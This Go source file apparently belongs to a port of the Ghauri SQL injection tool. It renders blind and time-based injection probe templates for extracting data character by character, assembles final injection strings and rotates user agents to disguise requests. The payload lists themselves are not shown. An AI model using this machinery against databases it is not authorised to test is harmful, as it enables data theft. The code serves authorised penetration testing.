package payloads

import (
	"fmt"
	"math/rand"
	"strings"
)

// Token names used in payload templates.
const (
	TokRandNum   = "[RANDNUM]"
	TokInference = "[INFERENCE]"
	TokSleepTime = "[SLEEPTIME]"
	TokOrigValue = "[ORIGVALUE]"
	TokQuery     = "{query}"
	TokPosition  = "{position}"
	TokChar      = "{char}"
)

// RenderBoolean replaces [RANDNUM] with a random int for detection probes.
func RenderBoolean(template string) string {
	n := rand.Intn(9000) + 1000
	s := strings.ReplaceAll(template, TokRandNum, fmt.Sprintf("%d", n))
	return s
}

// RenderVector replaces [INFERENCE] in a vector template with the given
// boolean expression, and [SLEEPTIME] / [RANDNUM] / [ORIGVALUE] as needed.
func RenderVector(vector, inference, origValue string, sleepSec int) string {
	s := strings.ReplaceAll(vector, TokInference, inference)
	s = strings.ReplaceAll(s, TokSleepTime, fmt.Sprintf("%d", sleepSec))
	s = strings.ReplaceAll(s, TokOrigValue, origValue)
	n := rand.Intn(9000) + 1000
	s = strings.ReplaceAll(s, TokRandNum, fmt.Sprintf("%d", n))
	return s
}

// RenderProbeLHS renders everything to the left of a data-extraction
// template's own "={char}" comparison, with {query} and {position} filled in.
// Callers append their own comparison (">", " NOT BETWEEN ...", " IN(...)").
//
// Splitting on the *template* matters: the extracted SQL expression routinely
// contains its own "=" (e.g. "WHERE(TABLE_SCHEMA=0x736870)"), so rewriting the
// first "=" of the rendered probe would corrupt the subquery instead of
// changing the comparison.
func RenderProbeLHS(template, queryable string, position int) string {
	lhs := template
	if i := strings.LastIndex(lhs, "="+TokChar); i >= 0 {
		lhs = lhs[:i]
	}
	s := strings.ReplaceAll(lhs, TokQuery, queryable)
	return strings.ReplaceAll(s, TokPosition, fmt.Sprintf("%d", position))
}

// RenderProbe builds the boolean expression for a single character probe.
// queryable: SQL expression; template: DATA_EXTRACTION_PAYLOADS entry.
func RenderProbe(template, queryable string, position, char int) string {
	s := strings.ReplaceAll(template, TokQuery, queryable)
	s = strings.ReplaceAll(s, TokPosition, fmt.Sprintf("%d", position))
	s = strings.ReplaceAll(s, TokChar, fmt.Sprintf("%d", char))
	return s
}

// RenderLengthProbe builds a length extraction probe.
func RenderLengthProbe(template, queryable string, position, char int) string {
	return RenderProbe(template, queryable, position, char)
}

// RenderNOCProbe builds a number-of-characters (length digit count) probe.
func RenderNOCProbe(template, queryable string, char int) string {
	s := strings.ReplaceAll(template, TokQuery, queryable)
	s = strings.ReplaceAll(s, TokChar, fmt.Sprintf("%d", char))
	return s
}

// BuildPayload combines prefix + payload + suffix into the final injection string.
func BuildPayload(prefix, payload, suffix string) string {
	return prefix + payload + suffix
}

// RandomUA returns a random user-agent string from the embedded list.
func RandomUA() string {
	if len(UserAgents) == 0 {
		return "Mozilla/5.0 (compatible; Ghauri)"
	}
	return UserAgents[rand.Intn(len(UserAgents))]
}
